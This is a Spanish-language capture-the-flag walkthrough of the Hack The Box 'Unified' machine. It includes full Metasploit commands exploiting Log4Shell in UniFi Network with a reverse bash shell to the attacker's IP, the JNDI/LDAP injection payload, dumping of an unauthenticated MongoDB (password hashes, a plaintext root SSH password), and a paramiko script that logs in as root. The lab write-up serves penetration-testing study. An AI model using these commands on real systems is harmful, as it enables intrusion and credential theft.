---
Estado: Completado
Plataforma: Hack The Box
SO: Linux
Dificultad: Muy Fácil
VectorInicial: Log4Shell (CVE-2021-44228) → RCE en UniFi Network
ServicioInicial: HTTPS (UniFi Network Application)
PuertoInicial: 8443
Credenciales:
  - root: NotACrackablePassword4U2022
Usuarios:
  - unifi (contenedor Docker)
  - michael
  - root
Privesc: Credenciales SSH en texto plano dentro de MongoDB sin autenticación
Tecnicas:
  - Enumeración de puertos y servicios
  - Identificación de versión por certificado TLS
  - Log4Shell / JNDI Injection (CVE-2021-44228)
  - RCE vía módulo de Metasploit
  - Enumeración de MongoDB sin autenticación
  - Extracción de hashes sha512crypt
  - Búsqueda de secretos en claro en colecciones NoSQL
  - Pivote de contenedor Docker a host real
Herramientas:
  - nmap
  - metasploit (ubiquiti_unifi_log4shell)
  - mongo shell
  - hashcat
  - python3 / paramiko
Fecha: 2026-08-22
---

Empezamos con el reconocimiento inicial de puertos sobre el objetivo, con la VPN de HTB ya levantada (`10.10.14.219` como IP de atacante).

```bash
 nmap -p- --min-rate 3000 -T4 -Pn 10.129.172.34

PORT     STATE SERVICE
22/tcp   open  ssh
6789/tcp open  ibm-db2-admin
8080/tcp open  http-proxy
8443/tcp open  https-alt
8843/tcp open  unknown
8880/tcp open  cddbp-alt
```

Lanzamos un segundo escaneo con detección de versiones y scripts por defecto sobre los puertos encontrados.

```bash
 nmap -p22,6789,8080,8443,8843,8880 -sC -sV -Pn 10.129.172.34

PORT     STATE SERVICE         VERSION
22/tcp   open  ssh             OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
6789/tcp open  ibm-db2-admin?
8080/tcp open  http            Apache Tomcat (language: en)
|_http-title: Did not follow redirect to https://10.129.172.34:8443/manage
8443/tcp open  ssl/nagios-nsca Nagios NSCA
| http-title: UniFi Network
|_Requested resource was /manage/account/login?redirect=%2Fmanage
| ssl-cert: Subject: commonName=UniFi/organizationName=Ubiquiti Inc./stateOrProvinceName=New York/countryName=US
| Not valid before: 2021-12-30T21:37:24
|_Not valid after:  2024-04-03T21:37:24
8843/tcp open  ssl/http        Apache Tomcat (language: en)
8880/tcp open  http            Apache Tomcat (language: en)
```

El certificado TLS de **8443** nos dice todo lo que necesitamos: `CN=UniFi`, emitido a finales de diciembre de 2021. Eso, sumado al título de la página (`UniFi Network`), apunta directamente a un controlador **Ubiquiti UniFi Network Application** en una ventana temporal muy concreta: la de **Log4Shell**.

```bash
 curl -sk https://10.129.172.34:8443/ -I
HTTP/1.1 302
Location: /manage
```

Con la sospecha confirmada, tiramos directamente del módulo de Metasploit para esta CVE en lugar del flujo manual (Burp + `rogue-jndi` + `tcpdump -i tun0 port 389` para verificar la llamada JNDI), ya que el módulo automatiza servidor LDAP, payload y *handler* en un solo paso.

```bash
 msfconsole -q

msf > use exploit/multi/http/ubiquiti_unifi_log4shell
msf exploit(ubiquiti_unifi_log4shell) > set RHOSTS 10.129.172.34
msf exploit(ubiquiti_unifi_log4shell) > set RPORT 8443
msf exploit(ubiquiti_unifi_log4shell) > set SSL true
msf exploit(ubiquiti_unifi_log4shell) > set SRVHOST 10.10.14.219
msf exploit(ubiquiti_unifi_log4shell) > set SRVPORT 389
msf exploit(ubiquiti_unifi_log4shell) > set LHOST 10.10.14.219
msf exploit(ubiquiti_unifi_log4shell) > set LPORT 4444
msf exploit(ubiquiti_unifi_log4shell) > set payload cmd/unix/reverse_bash
msf exploit(ubiquiti_unifi_log4shell) > exploit -j

[*] Started reverse TCP handler on 10.10.14.219:4444
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The target is running a vulnerable version
[+] Delivering the serialized Java object to execute the payload...
[*] Command shell session 1 opened (10.10.14.219:4444 -> 10.129.172.34:43822)
```

Por debajo, lo que hace el módulo es exactamente lo que haríamos a mano: el controlador registra el intento de login vía **Log4j2**, y ese log interpreta un payload JNDI colocado en el campo `remember` del JSON de `POST /api/login`. Al no estar parcheado (**CVE-2021-44228**), resuelve `${jndi:ldap://<atacante>:389/...}` contra nuestro servidor LDAP falso, que responde con una referencia a una clase Java maliciosa que la JVM del controlador descarga y ejecuta.

```bash
msf exploit(ubiquiti_unifi_log4shell) > sessions -c 'id' -i 1
[*] Running 'id' on shell session 1 (10.129.172.34)
uid=999(unifi) gid=999(unifi) groups=999(unifi)
```

Confirmamos también la versión exacta del paquete vulnerable directamente desde la shell:

```bash
msf exploit(ubiquiti_unifi_log4shell) > sessions -c 'dpkg -l | grep -i unifi' -i 1
ii  unifi   6.4.54-16067-1   all   Ubiquiti UniFi server
```

Con RCE como `unifi`, tocaba enumerar el entorno. El `ps aux --forest` reveló algo importante: no estamos en el host, sino dentro de un **contenedor Docker**.

```bash
msf exploit(ubiquiti_unifi_log4shell) > sessions -c 'ps aux --forest' -i 1
unifi     1  /sbin/docker-init -- /usr/local/bin/docker-entrypoint.sh unifi
unifi     7  bash /usr/local/bin/docker-entrypoint.sh unifi
unifi    17   \_ java -jar /usr/lib/unifi/lib/ace.jar start
unifi    67       \_ bin/mongod --dbpath /usr/lib/unifi/data/db --port 27117 --bind_ip 127.0.0.1
```

`UniFi` trae su propio **MongoDB** embebido, escuchando solo en loopback (`27117`) y, más importante, **sin autenticación configurada**. Desde dentro del contenedor podemos conectarnos directamente:

```bash
msf exploit(ubiquiti_unifi_log4shell) > sessions -c 'mongo --port 27117 ace --eval "db.admin.find().forEach(printjson)"' -i 1
{ "email" : "administrator@unified.htb", "name" : "administrator", "x_shadow" : "$6$Ry6Vdbse$8enM...4." }
{ "email" : "michael@unified.htb",       "name" : "michael",       "x_shadow" : "$6$spHwHYVF$mF/V...J0" }
{ "email" : "seamus@unified.htb",        "name" : "Seamus",        "x_shadow" : "$6$NT.hcX..$aFei...C." }
{ "email" : "warren@unified.htb",        "name" : "warren",        "x_shadow" : "$6$DDOzp/8g$VXE2...Z." }
{ "email" : "james@unfiied.htb",         "name" : "james",         "x_shadow" : "$6$ON/tM.23$cp3j...y1" }
```

Cinco cuentas de administrador de UniFi, todas con hash **sha512crypt** (`$6$`). Lanzamos `hashcat` contra `rockyou.txt` para intentar recuperar alguna contraseña en claro:

```bash
 hashcat -m 1800 -a 0 hashes.txt rockyou.txt -o cracked.txt -w 3
```

Tras varias horas de CPU sin resultado, cambiamos de estrategia: en lugar de seguir crackeando, revisamos **todas** las colecciones de la base `ace` en busca de campos que huelan a credenciales (`pass|secret|key|token|credential`), en vez de limitarnos a `admin.x_shadow`.

```bash
 mongo --port 27117 ace dump.js
```

Y ahí apareció lo interesante, en la colección `setting`, documento `key: "mgmt"` — la configuración de **"Device SSH Authentication"** que UniFi usa para autenticarse contra los dispositivos que gestiona:

```json
{
  "key": "mgmt",
  "x_ssh_enabled": true,
  "x_ssh_auth_password_enabled": true,
  "x_ssh_username": "root",
  "x_ssh_password": "NotACrackablePassword4U2022",
  "x_ssh_keys": []
}
```

El propio nombre de la contraseña se burla del intento de cracking. UniFi guarda esta credencial en claro para poder hacer SSH a los equipos que adopta, pero en esta máquina esa credencial es, literalmente, la del **usuario root del host** que aloja el contenedor. Probamos directamente:

```bash
 python3 -c "
import paramiko
c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect('10.129.172.34', username='root', password='NotACrackablePassword4U2022')
stdin, stdout, stderr = c.exec_command('id; hostname; cat /root/root.txt')
print(stdout.read().decode())
"

uid=0(root) gid=0(root) groups=0(root)
unified
[flag omitida]
```

Root directo por SSH, sin necesidad de escapar del contenedor ni de ninguna técnica adicional de escalada. Confirmamos la arquitectura real de la máquina inspeccionando Docker ya como root en el host:

```bash
 docker ps -a
CONTAINER ID   IMAGE                        NAMES
9d76ac67f1c1   jacobalberty/unifi:v6.4.54   unifi

 docker inspect unifi | grep -A3 Binds
"Binds": [
    "/opt/unifi:/unifi",
    "/home/michael:/home/michael"
],
```

Ahí se explica por qué `/home/michael/user.txt` era legible desde dentro del contenedor sin escapar de él: es un *bind mount* directo del host.

```bash
 cat /home/michael/user.txt
[flag omitida]
```

Con esto, máquina completada: `unifi` (contenedor) → MongoDB sin autenticación → credenciales root en claro → SSH directo como root en el host real.

**Reflexión:** el patrón más valioso de esta máquina no es Log4Shell en sí (ya muy trillado), sino recordar que cuando una base de datos embebida no tiene autenticación, el camino más corto casi nunca es crackear un hash — es mirar qué más guarda esa base de datos. Muchas herramientas de gestión de red almacenan en claro las credenciales que usan para autenticarse contra terceros sistemas, y eso las convierte en un objetivo mucho más jugoso que el propio panel de administración.
